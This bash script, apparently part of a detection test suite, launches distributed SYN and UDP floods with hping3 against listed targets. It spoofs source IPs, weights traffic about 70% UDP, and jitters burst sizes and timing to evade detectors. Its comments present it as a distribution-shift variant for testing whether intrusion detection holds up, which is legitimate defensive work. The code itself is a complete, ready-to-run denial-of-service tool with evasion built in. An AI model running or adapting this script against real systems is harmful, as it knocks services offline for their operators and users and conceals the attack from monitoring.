#!/bin/bash
# Distribution-shift variant of attack_mp_jittered: same burst timing
# discipline (never fully silent, jittered intensity), a genuinely
# different protocol weighting. The baseline splits sources evenly across
# syn/udp/icmp (round robin). Real botnets skew heavily toward one
# protocol depending on the toolkit, UDP-heavy for reflection/amplification
# style floods being common. This variant weights sources roughly 70% UDP,
# 30% SYN, 0% ICMP, to test whether detection holds against an attack
# protocol mix the training data never saw in this proportion.
#
# Usage: ./attack_shapeB [targets_file] [source_ips_file] [duration_seconds]

set -e
TARGETS_FILE="${1:-/tmp/targets.txt}"
SOURCES_FILE="${2:-/tmp/source_ips.txt}"
DURATION="${3:-150}"

mapfile -t TARGETS < "$TARGETS_FILE"
mapfile -t SOURCES < "$SOURCES_FILE"

PIDS=()

jittered_worker() {
    local src="$1" dst_ip="$2" dst_port="$3" proto="$4"
    local end=$(( $(date +%s) + DURATION ))
    while [ "$(date +%s)" -lt "$end" ]; do
        local count=$((RANDOM % 350 + 60))
        local interval_us=$((RANDOM % 2500 + 300))

        case "$proto" in
            syn)
                hping3 -S -p "$dst_port" -a "$src" -c "$count" -i "u${interval_us}" "$dst_ip" \
                    >> "/tmp/jfloodB_${src}_syn.log" 2>&1 || true
                ;;
            udp)
                hping3 --udp -p "$dst_port" -a "$src" -c "$count" -i "u${interval_us}" "$dst_ip" \
                    >> "/tmp/jfloodB_${src}_udp.log" 2>&1 || true
                ;;
        esac

        sleep "$(awk -v min=0.05 -v max=0.6 'BEGIN{srand('"$RANDOM"'); print min+rand()*(max-min)}')"
    done
}

i=0
for src in "${SOURCES[@]}"; do
    target="${TARGETS[$((i % ${#TARGETS[@]}))]}"
    dst_ip="${target%%:*}"
    dst_port="${target##*:}"
    # 70% UDP, 30% SYN: weight by index mod 10 instead of mod 3.
    if [ $((i % 10)) -lt 7 ]; then
        proto="udp"
    else
        proto="syn"
    fi

    jittered_worker "$src" "$dst_ip" "$dst_port" "$proto" &
    PIDS+=($!)
    i=$((i + 1))
done

echo "Started ${#PIDS[@]} shape-B flood workers across ${#TARGETS[@]} target(s), ~70/30 UDP/SYN."
echo "Running for ${DURATION}s..."
wait "${PIDS[@]}" 2>/dev/null || true
echo "Done."
